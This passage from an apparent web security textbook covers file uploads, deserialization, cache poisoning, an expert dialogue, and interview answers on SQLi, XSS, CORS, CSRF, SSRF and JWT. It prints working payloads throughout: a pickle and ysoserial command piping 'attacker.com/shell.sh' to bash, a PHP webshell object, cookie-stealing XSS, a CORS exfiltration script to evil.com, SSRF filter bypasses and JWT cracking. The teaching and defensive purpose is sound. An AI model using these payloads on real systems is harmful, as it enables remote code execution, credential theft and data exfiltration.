    save_path = UPLOAD_DIR / new_filename
    
    # 5. Verify no path traversal (should be impossible with UUID, but verify)
    if not str(save_path.resolve()).startswith(str(UPLOAD_DIR.resolve())):
        raise ValueError("Path traversal detected")
    
    with open(save_path, 'wb') as f:
        f.write(file_data)
    
    return new_filename
```

**Serving uploaded files:**

```nginx
# Serve uploads from separate subdomain with no PHP execution
# uploads.example.com → serves static files only
# app.example.com → application with PHP

server {
    server_name uploads.example.com;
    root /var/app/uploads;
    
    # Explicitly deny script execution
    location ~* \.(php|phtml|phar|pl|py|rb|sh)$ {
        deny all;
    }
    
    # Optional: run through antivirus via ClamAV
}
```

Additional controls:
- **Antivirus scanning:** ClamAV, cloud AV APIs on upload
- **Image re-encoding:** Strip metadata and re-encode images using PIL/ImageMagick (destroys embedded code)
- **CDN delivery:** Serve via CDN that strips execution context
- **Separate domain:** `uploads.example.com` with no execution capability ensures even successful upload doesn't lead to code execution

---

### 5.9.2 Deserialization Vulnerabilities

Serialization converts objects into a byte stream for storage or transmission. Deserialization reverses this. The danger: during deserialization, magic methods execute automatically, and if attacker-controlled data is deserialized, those methods can trigger arbitrary code execution.

#### PHP Deserialization

PHP's `unserialize()` function triggers `__wakeup()` and `__destruct()` magic methods automatically:

```php
class FileManager {
    public $filename = '/tmp/test.txt';
    public $data = '';
    
    function __destruct() {
        // Called automatically when object is garbage collected
        file_put_contents($this->filename, $this->data);
    }
}

// VULNERABLE: deserializing user input
$obj = unserialize($_COOKIE['user_data']);  // Attacker controls cookie!

// Attack: attacker crafts serialized object:
// O:11:"FileManager":2:{s:8:"filename";s:23:"/var/www/html/shell.php";s:4:"data";s:30:"<?php system($_GET['cmd']); ?>";}
// When deserialized, __destruct() writes the PHP shell to webroot
```

PHP gadget chains involve chaining multiple class instances through their magic methods to achieve arbitrary code execution using only classes already loaded by the application.

#### Java Deserialization

Java's `ObjectInputStream.readObject()` is the classic vector:

```java
// VULNERABLE server-side code
ObjectInputStream ois = new ObjectInputStream(request.getInputStream());
Object obj = ois.readObject();  // Deserializes attacker-controlled bytes
```

**ysoserial** generates Java deserialization payloads using known gadget chains:

```bash
# Generate payload using Apache Commons Collections gadget chain
java -jar ysoserial.jar CommonsCollections1 'curl http://attacker.com/shell.sh | bash' > payload.ser

# Generate payload for other gadget chains
java -jar ysoserial.jar CommonsCollections6 'id > /tmp/pwned' > payload.ser
java -jar ysoserial.jar Spring1 'whoami' > payload.ser

# Send payload to vulnerable endpoint
curl -X POST https://target.com/api/deserialize      --data-binary @payload.ser      -H "Content-Type: application/octet-stream"
```

Common gadget chains that enable RCE via deserialization:
- Apache Commons Collections (CC1 through CC7)
- Spring Framework
- Apache Groovy
- Hibernate
- Apache Commons BeanUtils

#### Python Pickle

Python's `pickle` module is notoriously dangerous with untrusted data:

```python
import pickle
import os

# VULNERABLE code
class VulnerableApp:
    def load_user_session(self, data):
        return pickle.loads(data)  # NEVER do this with untrusted data!

# Attacker crafts malicious pickle:
class Exploit:
    def __reduce__(self):
        # __reduce__ is called during unpickling
        return (os.system, ('curl http://attacker.com/shell.sh | bash',))

malicious_pickle = pickle.dumps(Exploit())
# When the server calls pickle.loads(malicious_pickle):
# → os.system('curl http://attacker.com/shell.sh | bash') runs
```

The `__reduce__` method returns a callable and arguments; pickle calls it automatically during deserialization, directly enabling arbitrary code execution.

#### Node.js Deserialization

```javascript
// Vulnerable: node-serialize library
const serialize = require('node-serialize');
const userInput = req.cookies.profile;
const obj = serialize.unserialize(userInput);  // RCE if input contains IIFE

// Malicious serialized string containing Immediately Invoked Function Expression:
// {"rce":"_$$ND_FUNC$$_function(){require('child_process').exec('id')}()"}
//                                                                       ^^ IIFE: auto-executes
```

YAML deserialization (js-yaml):

```javascript
// js-yaml with unsafe load (deprecated but still common)
const yaml = require('js-yaml');
const obj = yaml.load(userInput);  // Dangerous in older versions

// Malicious YAML:
// !!js/undefined
// Or using yaml 3.x: "!!js/function" gadgets
```

#### Defense Against Deserialization

```python
# WRONG: deserialize arbitrary user input
import pickle
data = pickle.loads(user_input)

# CORRECT: use safe data formats
import json
data = json.loads(user_input)   # JSON has no concept of arbitrary objects/code

# If you must deserialize: sign and verify before deserializing
import hmac
import hashlib

SECRET = b'strong-secret-key-256-bits'

def safe_serialize(obj):
    data = pickle.dumps(obj)
    sig = hmac.new(SECRET, data, hashlib.sha256).hexdigest()
    return sig + ':' + data.hex()

def safe_deserialize(signed_data):
    sig, hex_data = signed_data.split(':', 1)
    data = bytes.fromhex(hex_data)
    expected_sig = hmac.new(SECRET, data, hashlib.sha256).hexdigest()
    if not hmac.compare_digest(sig, expected_sig):
        raise ValueError("Signature mismatch — tampering detected")
    return pickle.loads(data)  # Only deserialize if signature is valid
```

**Defense summary:**
- **Primary:** Never deserialize untrusted data. Use JSON or Protocol Buffers instead.
- **If unavoidable:** Cryptographically sign serialized data; verify signature before deserializing
- **Java-specific:** Use serialization filters (`ObjectInputFilter`); tools like SerialKiller and NotSoSerial create allowlists of deserializable classes
- **Runtime protection:** RASP (Runtime Application Self-Protection) tools can detect deserialization exploits mid-execution
- **Least privilege:** Even if RCE occurs, a low-privilege process limits blast radius

---

### 5.9.3 Web Cache Poisoning

Web caches (CDNs, reverse proxies, shared caches) store responses and serve them to multiple users. Cache poisoning tricks the cache into storing a malicious response that is then served to every subsequent visitor.

#### How Caches Work

A cache stores responses based on a **cache key** — typically the URL and Host header:

```
Request:  GET /home HTTP/1.1
          Host: example.com

Cache key: example.com + /home

If this response is cached, all users requesting example.com/home
get the same cached response.
```

#### Unkeyed Inputs

Some request headers affect the server's response but are NOT included in the cache key. These "unkeyed inputs" are the core of cache poisoning:

```
Cache key (determines which cached response to serve):
  - Host header
  - URL path and query string
  - (sometimes) Accept-Language header

NOT in cache key (unkeyed — affects response but not cache lookup):
  - X-Forwarded-Host
  - X-Forwarded-Port
  - X-Forwarded-Scheme
  - X-Original-URL
  - X-Rewrite-URL
  - X-Host
  - Forwarded header
```

#### Cache Poisoning Attack Flow

```
Step 1: Identify unkeyed header reflected in response

  GET /home HTTP/1.1
  Host: example.com
  X-Forwarded-Host: attacker.com

  Response (not from cache):
  <script src="https://attacker.com/analytics.js"></script>
                           ^^^^^^^^^^^
  The X-Forwarded-Host was reflected in the JS src URL!
  This response is cached with cache key: example.com + /home

Step 2: Cache stores the poisoned response
  Cache key: example.com/home → poisoned HTML

Step 3: All subsequent users requesting example.com/home:
  Browser: GET /home (no X-Forwarded-Host)
  Cache key matches: example.com/home
  Cache serves: poisoned response with attacker.com JS
  Victim's browser loads attacker.js → XSS for every user!
```

Visual attack diagram:

```
  Attacker                         Cache                        App Server
     |                               |                               |
     |-- GET /home                -> |                               |
     |   X-Forwarded-Host:           |-- cache miss                ->|
     |     attacker.com              |                               |
     |                               |<-- Response with             -|
     |                               |    src="attacker.com/x.js"   |
     |                               |                               |
     |                               | Cache stores response         |
     |                               | with key: /home               |
     |<-- Poisoned response ---------|                               |
     |                               |                               |
  Victim                             |                               |
     |-- GET /home ----------------> |                               |
     |                               | Cache hit! Serve stored response
     |<-- Poisoned response ---------|
     |   (loads attacker.com/x.js)   |
     |                               |
  Victim's browser loads attacker's JS → XSS executed for victim
```

#### Common Unkeyed Headers Leading to Poisoning

```http
X-Forwarded-Host: attacker.com
# Reflected in: absolute URLs in HTML, redirect targets, CSRF token URLs

X-Forwarded-Port: 443
# Reflected in: port portions of URLs

X-Forwarded-Scheme: http
# Used in: redirect from HTTP to HTTPS (reflects back wrong scheme)

X-Original-URL: /admin
# Can override the actual requested URL in some frameworks

X-Host: attacker.com
# Alternative to X-Forwarded-Host, same effect
```

#### Web Cache Deception (Reverse Attack)

Web cache deception is the inverse — instead of poisoning the cache with malicious content, the attacker tricks the cache into storing the *victim's* authenticated response:

```
Normal cache behavior:
  /profile → authenticated, dynamic → Cache-Control: no-store → not cached

Attack:
  Attacker tricks victim into visiting:
  https://target.com/profile/nonexistent.css

Server behavior:
  - Ignores the unrecognized path component .css
  - Returns /profile response (victim's authenticated data)
  - Response might lack proper Cache-Control headers

Cache behavior:
  - Sees .css extension
  - Assumes static file — caches it!
  - Stores victim's profile response with cache key: /profile/nonexistent.css

Attacker then requests:
  GET /profile/nonexistent.css
  → Gets victim's cached profile data!
```

This is commonly used to steal session information, CSRF tokens, personal data, and API keys embedded in pages.

#### Defense Against Cache Poisoning

**1. Vary header — include all inputs that affect response:**

```http
HTTP/1.1 200 OK
Vary: X-Forwarded-Host, Accept-Encoding, Accept-Language
Cache-Control: public, max-age=3600
```

When a header is in the `Vary` list, it becomes part of the cache key. Different `X-Forwarded-Host` values → different cache entries → poisoned entry only served to requests with attacker's header.

**2. Cache-Control for authenticated/dynamic responses:**

```http
# For pages containing user-specific or sensitive content:
Cache-Control: no-store, private

# This prevents the response from being stored in any shared cache
```

**3. Strip unrecognized headers at the CDN/load balancer:**

```nginx
# Nginx: remove potentially dangerous forwarding headers from external requests
server {
    # Remove headers that could poison cache or enable SSRF
    proxy_set_header X-Forwarded-Host "";
    proxy_set_header X-Original-URL "";
    proxy_set_header X-Rewrite-URL "";
    proxy_set_header X-Host "";
    
    # Only set trusted forwarding headers internally
    proxy_set_header X-Real-IP $remote_addr;
    proxy_set_header X-Forwarded-For $proxy_add_x_forwarded_for;
}
```

**4. Validate Host header:**

```python
ALLOWED_HOSTS = ['example.com', 'www.example.com']

def validate_host(request):
    host = request.headers.get('Host', '').split(':')[0]
    if host not in ALLOWED_HOSTS:
        raise BadRequest(f"Invalid Host header: {host}")
```

**5. Defense against cache deception:**

```http
# Require correct Content-Type for all routes
# Return 404 for paths that don't exist rather than falling back to parent route
# Add Cache-Control: no-store to all authenticated responses

Cache-Control: no-store
```

**6. Cache key normalization:**

Configure your CDN to normalize and sanitize cache keys — remove query parameters that shouldn't vary responses, and strip headers that shouldn't be in the cache key.

#### Cache Poisoning Tools and Testing

```bash
# Param Miner (Burp extension): discovers unkeyed inputs automatically
# Install in Burp → Extensions → BApp Store → Param Miner
# Right-click request → Extensions → Param Miner → Guess headers

# Manual testing: add headers one by one and check if reflected
curl -H "X-Forwarded-Host: canary12345.attacker.com" https://target.com/

# Check cache headers in response
curl -I https://target.com/ | grep -i "cache\|age\|via\|x-cache"
# X-Cache: HIT/MISS tells you if response came from cache
# Age: 3600 tells you how long it's been cached
```

---

### 5.9.4 Section Summary: Defense-in-Depth Principles

This section covered six distinct vulnerability classes. Common threads run through all defenses:

**Never trust client-supplied data for:**
- File names or types (file upload)
- Serialized object data (deserialization)
- URLs to fetch server-side (SSRF)
- XML content (XXE)
- Template strings (SSTI)
- Shell commands (command injection)

**Separation of concerns:**
- Uploaded files served from separate domain (no execution)
- Internal APIs not accessible from application tier
- Template rendering isolated from user input

**Monitoring and detection:**
- Log all authorization failures (IDOR attempts)
- Monitor for outbound requests to unexpected destinations (SSRF)
- Alert on deserialization errors (exploitation attempts)
- WAF rules for known payloads (defense-in-depth, not primary control)

**Principle of least privilege:**
- Web server process cannot write to webroot (file upload RCE mitigation)
- Application cannot reach internal management networks (SSRF blast radius reduction)
- Deserialization class allowlists restrict which objects can be created (Java)

These principles, applied consistently, significantly raise the cost of exploitation even when individual controls fail.

---

## 🤖 Expert Discussion — Chapter 5: Web Application Security

**Alex:** Let's start with SQL injection. In 2024, with parameterized queries widely understood, why are we still seeing SQLi in production systems?

**Jordan:** Three reasons. First, legacy codebases. Banks and insurers run systems from the early 2000s where every query is string-concatenated. Refactoring 500,000 lines of legacy code is expensive and risky, so it persists. Second, junior developers who genuinely don't know. The number of tutorials online that show vulnerable string concatenation for "simplicity" is astonishing. Stack Overflow answers from 2008 still rank highly. Third, and most insidious, developers who know parameterized queries but make exceptions — "this column name can't be parameterized so I'll concatenate just this part." And that one non-parameterized fragment is exactly what an attacker targets.

**Alex:** What about NoSQL injection? Teams move to MongoDB thinking they've escaped SQLi.

**Jordan:** They've escaped SQL injection and walked into NoSQL injection. MongoDB's query language uses JSON objects. If you take user input and include it in a query object without sanitization, you can inject MongoDB operators. Classic example: login form that passes username and password directly into the query object. Attacker sends username as the object {"$gt": ""} and suddenly the query becomes "find users where username is greater than empty string" — which matches every user. You're authenticated as the first user in the database. The fix is identical in principle to SQLi: treat user input as data, not as query structure. Use explicit type checking and reject any input that is not a string before using it in a query field.

**Alex:** Walk me through how you'd approach XSS in a single-page application using React.

**Jordan:** React's JSX auto-escapes variables in {curly braces}, so the main risk surface shrinks dramatically. The danger zones are: dangerouslySetInnerHTML — if you use it, you're manually opting out of React's escaping; href and src attributes where you can inject javascript: URLs if you're not validating; direct DOM manipulation via refs bypassing React's rendering; and third-party libraries that render HTML. The developer mindset I try to establish is: React's default is safe; any time you're doing something that feels "unsafe" or requires an escape hatch, that's a security decision that needs review. DOMPurify should wrap any user content going into dangerouslySetInnerHTML. URL validation should reject anything not starting with http:// or https://.

**Alex:** CSP — what's your practical experience deploying it in large applications?

**Jordan:** It's hard. Large applications accumulate inline scripts and styles over years. Google's own research showed that domain-based CSP allowlists are almost always bypassable because some allowed domain inevitably has a JSONP endpoint or AngularJS gadget. The only CSP that provides real XSS protection is nonce-based with strict-dynamic. And that requires server-side code changes to generate and inject nonces into every script tag on every page. For SPAs where the HTML shell is static — that's doable. For server-rendered applications with dozens of templates — it requires a systematic refactor. My recommendation: deploy CSP in report-only mode first, collect 2-4 weeks of violations, build your nonce infrastructure, then enforce. Teams that skip report-only and go straight to enforcement break their own site in production and then remove CSP entirely out of frustration.

**Alex:** JWT vulnerabilities — the algorithm confusion attack particularly. How does it work in practice?

**Jordan:** The critical precondition is that the server's public key is accessible to the attacker — which is true more often than you'd think. Public keys are published in JWKS endpoints (/api/.well-known/jwks.json), embedded in documentation, present in certificate files in repositories. The attacker downloads the public key in PEM format, switches the JWT header's alg from RS256 to HS256, modifies the payload (e.g., adds "admin": true), and signs the whole thing with the public key as the HMAC secret. A vulnerable server that says "this token claims to use HS256, let me verify with my key" — but uses its RS256 public key as the HS256 secret — accepts the forged token as valid. The defense: never accept the algorithm from the token's header. Your verification code should specify the expected algorithm explicitly: jwt.verify(token, publicKey, {algorithms: ['RS256']}).

**Alex:** SSRF against cloud metadata — how impactful is this in practice?

**Jordan:** Extremely impactful. The classic scenario: web application has a URL-fetching feature (preview links, webhook testing, PDF generation from URL). Attacker submits http://169.254.169.254/latest/meta-data/iam/security-credentials/. The server fetches it, returns the instance's IAM role credentials — access key, secret key, session token — and the application helpfully displays or logs them. With those credentials, the attacker has whatever permissions that IAM role has. If it's an overly permissive role (and they often are), that's S3 buckets with customer data, RDS instances, Lambda functions. The CapitalOne breach (2019, $80M fine) was essentially this pattern: SSRF against EC2 metadata → IAM credentials → S3 data exfiltration. AWS now defaults to IMDSv2 which requires a PUT request to get a token before metadata is accessible — this blocks naive SSRF. But plenty of infrastructure still runs IMDSv1.

**Alex:** What's your take on CORS misconfigurations versus CSRF — which do you see more in the wild?

**Jordan:** CSRF has become rarer thanks to SameSite cookies being default-Lax in Chrome since 2020. That single browser change killed the majority of traditional CSRF attacks because POST requests via hidden forms no longer carry cookies. But CORS misconfigurations are still rampant, especially in APIs. The pattern I see most: an API server that checks if the Origin header is present and, if so, echoes it back as ACAO. This is nearly universal in quickly-built microservices where developers didn't want to maintain an allowlist. The impact is often underestimated — teams think "it's just reading data, not executing actions" but reading private API responses enables account enumeration, PII exfiltration, CSRF token theft (then you use the token to write), and authentication bypass in complex flows.

**Alex:** Web cache poisoning — what's the most impactful example you've seen?

**Jordan:** The X-Forwarded-Host header is the classic. An application reflects X-Forwarded-Host in its response for host-relative URL generation: "I'll generate all my asset URLs relative to the host I was forwarded from." An attacker sends X-Forwarded-Host: attacker.com. The response now contains script src pointing to attacker.com. The CDN caches this response for the homepage — the most-cached page on the site. Every visitor for the next N hours (until cache TTL expires) gets served a page that loads JavaScript from attacker.com. That's stored XSS with CDN-scale distribution. James Kettle's research at PortSwigger documented dozens of major websites vulnerable to this. The fix is both technical (never reflect unkeyed headers) and operational (include all response-affecting inputs in cache keys, or strip the headers at the edge before the application sees them).

**Alex:** File upload vulnerabilities — what's the most creative bypass you've encountered?

**Jordan:** SVG files are underappreciated as an attack vector. SVGs are XML files that can contain embedded script tags. If a site allows SVG uploads and serves them with Content-Type: image/svg+xml, any visitor who views that image in the browser will execute the embedded JavaScript. Attackers often think only about .php uploads but SVG stored XSS affects even sites that properly rename files and store them outside the webroot — because SVGs served from the same origin can execute script in that origin's context. The mitigation: either convert SVGs to raster (lossy but safe), strip script tags with an SVG sanitizer like svg-sanitizer, or serve ALL user uploads from a separate origin (upload.example.com rather than example.com) so any XSS in uploads doesn't affect the main application cookie.

**Alex:** Deserialization — how do you explain the risk to a development team that doesn't understand it?

**Jordan:** I use this analogy: imagine you have a magic note that when someone reads it aloud, it executes a spell. Deserialization is reading that note aloud. If you received that note from a stranger (untrusted source), you have no idea what spell it will cast. The "magic methods" in PHP (__destruct, __wakeup) and Java (readObject, finalize) are the spellcasting mechanisms — they run automatically when the object is deserialized, regardless of whether the developer intentionally called them. Gadget chains are pre-existing spells in the libraries you're already using — AttackerTools::weaponize() doesn't need to be in your code if Apache Commons Collections already provides the pieces. The analogy lands because it explains why "I'm not deserializing anything dangerous" misses the point — any deserialization of untrusted input is dangerous, because it's the classes already loaded in memory that form the gadgets.

**Alex:** Let's talk about the OWASP Top 10 for APIs specifically. How does it differ from the web app Top 10?

**Jordan:** APIs have a distinct profile. Broken Object Level Authorization (BOLA, API1) is essentially IDOR — change an ID in a request and get another user's data. It's the top API vulnerability because APIs expose object IDs directly in URLs and bodies, and developers often focus on authentication (can this user call the API) without implementing authorization (can this user access THIS object). Broken Authentication (API2) manifests differently — API keys in URLs (appear in logs and Referer), JWT without expiry, no refresh token rotation. Excessive Data Exposure (API3) is unique to APIs: the backend returns the full database object and the frontend filter hides sensitive fields — but the data is still in the HTTP response where an attacker can see it. Unrestricted Resource Consumption (API4) — rate limiting failures that enable enumeration, credential stuffing, and DoS. The web app Top 10 assumes a human clicking through a browser; the API Top 10 assumes an attacker with full programmatic access who will methodically probe every parameter.

**Alex:** What is your single most important recommendation for web application security in 2024?

**Jordan:** Shift security left by making insecure patterns impossible rather than discouraged. If your ORM makes parameterized queries the only way to query the database, SQLi is architecturally eliminated. If your template engine auto-escapes by default and dangerouslySetInnerHTML requires a code review annotation, XSS becomes a deliberate exception. If your API framework requires authentication middleware to be explicitly opted out rather than opted in, auth bypasses require deliberate decisions. The attackers will always find the ten percent of your codebase where someone made an exception. Your goal is to reduce that to near zero by making the secure path the path of least resistance — the default, the template, the thing that just works without thinking about security.

**Alex:** That's a strong note to end on.

---

## 🎯 Top 10 Interview Questions — Chapter 5: Web Application Security

---

### Question 1: Explain the Same-Origin Policy and why it is the foundation of browser security. What does it prevent and what does it not prevent?

**Answer:**

The Same-Origin Policy (SOP) is a browser security mechanism that restricts how scripts from one origin can interact with resources from a different origin. An origin is defined as the combination of scheme (http/https), host (domain), and port number. Two URLs share the same origin only if ALL three components match exactly.

**What SOP prevents:**
SOP prevents a script running on `evil.com` from reading responses from `bank.com`. When JavaScript on evil.com attempts `fetch('https://bank.com/account/balance')`, the browser will send the request (including the victim's bank.com cookies) but will block evil.com's JavaScript from reading the response. This prevents cross-origin data theft — without SOP, visiting any malicious website while logged into your bank, email, or social network would immediately expose all your private data.

**What SOP does NOT prevent:**
- Sending cross-origin requests: the browser sends the request — only reading the response is blocked. This is why CSRF is possible.
- Loading cross-origin images, CSS, fonts, videos: these are "simple loads" — data is rendered/applied but not accessible to JavaScript.
- HTML form submissions: forms can POST cross-origin without JavaScript, which is why CSRF via hidden form is possible.
- Script execution from cross-origin URLs: `<script src="https://cdn.example.com/lib.js">` loads and executes, but the script content itself cannot be read by the page.
- postMessage API: explicit opt-in cross-origin communication (must validate origin in handler).

**Security implication:** SOP prevents reading, not writing. CSRF exploits this gap — it causes the browser to write (perform actions) cross-origin while CORS misconfigurations exploit the controlled exceptions to the reading restriction.

---

### Question 2: What is SQL injection and how do parameterized queries prevent it? Give examples of different SQLi types.

**Answer:**

SQL injection occurs when user-supplied input is incorporated into a SQL query without proper sanitization, allowing an attacker to alter the query's logic. The fundamental problem is treating data as code.

**Classic example:**
```python
# Vulnerable:
query = "SELECT * FROM users WHERE username='" + username + "' AND password='" + password + "'"
# Input: username = admin'-- 
# Query becomes: SELECT * FROM users WHERE username='admin'--' AND password='anything'
# The -- comments out the password check -> login as admin
```

**Types of SQL Injection:**

1. **Union-Based (In-Band):** Append a UNION SELECT to extract data directly in the response. Requires matching column count and compatible types. `' UNION SELECT username, password, null FROM users--`

2. **Error-Based (In-Band):** Trigger database errors that contain extracted data. MySQL: `extractvalue(1, concat(0x7e, (SELECT version())))` makes the error message contain the version string.

3. **Blind Boolean-Based:** Application returns different responses for true/false conditions. `' AND (SELECT SUBSTRING(password,1,1) FROM users WHERE username='admin')='a'--` — try each character, each position.

4. **Blind Time-Based:** Database executes sleep if condition is true. `' AND IF(1=1, SLEEP(5), 0)--` — 5-second delay confirms condition is true. Extremely slow but works with fully opaque responses.

5. **Out-of-Band:** Data exfiltrated via DNS/HTTP from database server. MySQL: `' AND LOAD_FILE(concat('\\\\',version(),'.attacker.com\\x'))--` triggers DNS lookup to attacker-controlled server.

**How parameterized queries prevent it:**
```python
# Safe -- parameterized:
cursor.execute("SELECT * FROM users WHERE username = %s AND password = %s", (username, password))
```
The query structure is compiled first with placeholders. User input is then bound as data — the database engine treats it as a literal value, never as SQL syntax. An input of `admin'--` is treated as the literal string "admin'--" and compared against usernames, not interpreted as SQL.

**Key principle:** The query structure and user data must be separated. Parameterized queries enforce this separation at the language/driver level.

---

### Question 3: What is the difference between Reflected, Stored, and DOM-Based XSS? How would you exploit and defend against each?

**Answer:**

All three XSS types involve injecting malicious JavaScript that executes in a victim's browser, but they differ in delivery mechanism, persistence, and impact.

**Reflected XSS:**
The payload travels in the request and is immediately "reflected" in the response without being stored. Delivery requires tricking the victim into clicking a malicious link: `https://site.com/search?q=<script>alert(document.cookie)</script>`. The server includes the unsanitized q parameter in the HTML response. Exploitation requires each victim to click the crafted URL — typically via phishing. The payload is not stored; it only executes once per click.

**Stored XSS (Persistent):**
The payload is stored in the database and served to all users who view the affected content. A comment field that stores `<script>fetch('https://evil.com/?c='+document.cookie)</script>` and renders it unescaped executes for every visitor to that page. One injection affects potentially thousands of victims. Higher impact — no per-victim phishing required.

**DOM-Based XSS:**
The payload is processed entirely by client-side JavaScript. The server never sees the malicious input — it goes from URL fragment to DOM without a server round-trip. Example: A page's JavaScript reads `location.hash` and writes it to `innerHTML`:
```javascript
document.getElementById('content').innerHTML = location.hash.slice(1);
```
Navigate to `site.com/page#<img src=x onerror=alert(1)>` — the XSS fires entirely in the browser. DOM XSS requires understanding JavaScript sources (where attacker-controlled data enters) and sinks (where that data is used dangerously).

**Defense:**
- Output encoding: HTML-encode all user data in HTML context (`<` -> `&lt;`), JavaScript-encode in script context
- DOMPurify for HTML that must allow some tags
- Avoid dangerous sinks: innerHTML, document.write(), eval()
- CSP with nonces: blocks unauthorized script execution even if injection succeeds
- HttpOnly cookies: mitigate the impact of cookie theft via XSS

---

### Question 4: Explain CORS misconfigurations. What is the most dangerous configuration and how would you exploit it?

**Answer:**

CORS (Cross-Origin Resource Sharing) is the browser mechanism that selectively relaxes the Same-Origin Policy, allowing specific cross-origin requests to read responses. Misconfigurations allow unauthorized origins to read authenticated responses, leading to data exfiltration and account takeover.

**Most dangerous misconfiguration — Origin reflection with credentials:**
```python
# Vulnerable server:
def cors_middleware(request, response):
    origin = request.headers.get('Origin')
    if origin:  # Any origin gets approved!
        response.headers['Access-Control-Allow-Origin'] = origin
        response.headers['Access-Control-Allow-Credentials'] = 'true'
```

**Exploitation:**
The attacker hosts this on evil.com:
```javascript
fetch('https://victim-api.com/api/user/profile', {
    credentials: 'include'  // Send victim's session cookies
})
.then(response => response.json())
.then(data => {
    // data = victim's private profile
    fetch('https://evil.com/collect', {
        method: 'POST',
        body: JSON.stringify(data)
    });
});
```
Because the server reflects `Origin: https://evil.com` back as `ACAO: https://evil.com` AND sets `ACAC: true`, the browser allows evil.com's JavaScript to read the authenticated response.

**Chained to account takeover:** If the API has an email-change endpoint and the CSRF tokens are readable via the CORS misconfiguration, the attacker reads the CSRF token then changes the victim's email, then resets the password.

**Other dangerous misconfigurations:**
- Trusting `null` origin: sandboxed iframes can send `Origin: null` -> bypassed by attacker's iframe
- Regex failures: `^https://trusted\.com` without `$` anchor matches `trusted.com.evil.com`
- Wildcard `*` with credentials: browsers reject this combination (cannot be exploited directly, but encourages dangerous workarounds)

---

### Question 5: What is CSRF and how does SameSite cookie attribute prevent it? What are the limitations?

**Answer:**

Cross-Site Request Forgery (CSRF) tricks an authenticated user's browser into sending an unintended request to a target site. Since browsers automatically include cookies with requests, the target site cannot distinguish the legitimate user from the attacker-triggered request.

**Classic attack:**
```html
<!-- On evil.com: -->
<form action="https://bank.com/transfer" method="POST" id="csrf">
    <input name="to" value="attacker_account">
    <input name="amount" value="50000">
</form>
<script>document.getElementById('csrf').submit()</script>
```
When the victim visits evil.com while logged into bank.com, the form auto-submits with the victim's bank.com session cookie -> transfer executes.

**SameSite Cookie Attribute:**

`SameSite=Strict`: Cookie is NEVER sent with cross-site requests. Evil.com -> bank.com request carries no session cookie -> server treats as unauthenticated -> CSRF impossible. Limitation: breaks legitimate cross-site flows (OAuth redirects, payment redirects that return to your site with the session intact).

`SameSite=Lax` (Chrome default since 2020): Cookie sent only for top-level navigation GET requests (user clicking a link) — not for POST, AJAX, or subresource requests from cross-site context. Prevents most CSRF. Limitation: GET requests with side-effects (bad design but exists) are still vulnerable; cross-site POST for 120 seconds after setting cookie (Chrome's 2-minute lax exception for new cookies).

`SameSite=None; Secure`: Cookie sent in all cross-site contexts. Needed for legitimate cross-site cookie sharing (embedded payment forms, SSO). Provides no CSRF protection.

**Limitations of SameSite:** Subdomain attacks — if `uploads.example.com` is attacker-controlled (XSS, subdomain takeover), it is considered "same-site" with `example.com` and can make SameSite-Lax requests carrying cookies. SameSite does not protect against subdomain attacks.

**Defense-in-depth:** SameSite + CSRF synchronizer tokens. Tokens ensure even if SameSite fails, the attacker lacks the token value.

---

### Question 6: Describe SSRF (Server-Side Request Forgery). What can an attacker achieve through SSRF against a cloud-hosted application?

**Answer:**

Server-Side Request Forgery (SSRF) occurs when an attacker can cause a server to make HTTP requests to an attacker-specified URL. This turns the server into a proxy for accessing resources the attacker cannot reach directly.

**Common vulnerable functionality:** URL preview/screenshot services, webhooks that call user-provided URLs, PDF generators that fetch CSS/images from URLs, file import from URL features, API integrations that forward user-supplied endpoints.

**Cloud metadata — critical impact:**
The most severe SSRF target in cloud environments is the Instance Metadata Service (IMDS):
- AWS: `http://169.254.169.254/latest/meta-data/iam/security-credentials/[role-name]`
- GCP: `http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token`
- Azure: `http://169.254.169.254/metadata/instance?api-version=2021-02-01`

A successful hit on the AWS IMDS endpoint returns the EC2 instance's IAM role credentials (access key, secret key, session token). With these credentials, the attacker has all permissions that the IAM role has — S3 access, DynamoDB, EC2 management, Lambda invocation, secrets in Secrets Manager. The CapitalOne breach (2019) followed this exact path through an SSRF vulnerability.

**Additional SSRF targets:**
- Internal admin panels (localhost/admin, internal load balancer endpoints)
- Internal APIs on RFC1918 addresses (192.168.x.x, 10.x.x.x)
- Kubernetes API server (10.96.0.1:443)
- Redis without authentication (redis://127.0.0.1:6379)
- Elasticsearch (127.0.0.1:9200/_cat/indices)

**Bypass techniques:**
- `http://127.0.0.1` -> blocked -> try `http://0177.0.0.1` (octal) or `http://2130706433` (decimal) or `http://[::1]` (IPv6 loopback)
- DNS rebinding: register domain that resolves to 1.2.3.4 initially but switches to 127.0.0.1 after TTL
- Open redirect: `http://trusted.com/redirect?to=http://169.254.169.254/`

**Defense:** Allowlist permitted destination domains/IPs; block RFC1918 and link-local ranges at network level; enforce IMDSv2 (requires PUT request with a token — blocks naive SSRF); use a dedicated egress proxy that enforces the allowlist.

---

### Question 7: How do JWT vulnerabilities work? Explain the algorithm confusion attack in detail.

**Answer:**

JSON Web Tokens (JWTs) are signed tokens used for authentication and authorization. They consist of three base64url-encoded parts: header (algorithm and type), payload (claims/data), and signature. Vulnerabilities arise when signature verification is implemented incorrectly.

**Algorithm None Attack:**
The JWT header specifies the signing algorithm. If a server trusts the header's `alg` field without restriction, an attacker can set `alg: "none"` and strip the signature entirely. A vulnerable server that says "the token says alg=none, so I won't check a signature" accepts unsigned tokens with any payload.

**Algorithm Confusion (RS256 -> HS256) — the most sophisticated attack:**

Step 1: Server uses RS256 (RSA asymmetric signature). The server signs with its private key and verifies with its public key. The public key is accessible (JWKS endpoint, documentation, etc.).

Step 2: Attacker downloads the server's RSA public key (PEM format).

Step 3: Attacker creates a new JWT with:
- Header: `{"alg": "HS256", "typ": "JWT"}`
- Payload: `{"sub": "admin", "role": "administrator"}`
- Signs it using HMAC-SHA256 with the RSA PUBLIC KEY as the HMAC secret

Step 4: Vulnerable server logic:
```javascript
// Vulnerable - reads algorithm from token header
const alg = jwt.header.alg  // attacker controlled: "HS256"
if (alg === 'HS256') {
    verify(token, serverPublicKey)  // Using public key as HMAC secret!
} else if (alg === 'RS256') {
    verify(token, serverPublicKey)  // Using public key for RSA verify
}
```
Since the attacker signed with the public key as the HS256 secret, and the server uses the public key as the HS256 secret for verification, the signature is valid -> token accepted as administrator.

**Other JWT vulnerabilities:**
- Weak HS256 secret: `hashcat -a 0 -m 16500 token.txt wordlist.txt` — cracks weak secrets
- JWK header injection: embed a custom public key in the JWT header; server uses it to verify
- JKU/X5U injection: point to attacker-controlled JWKS endpoint
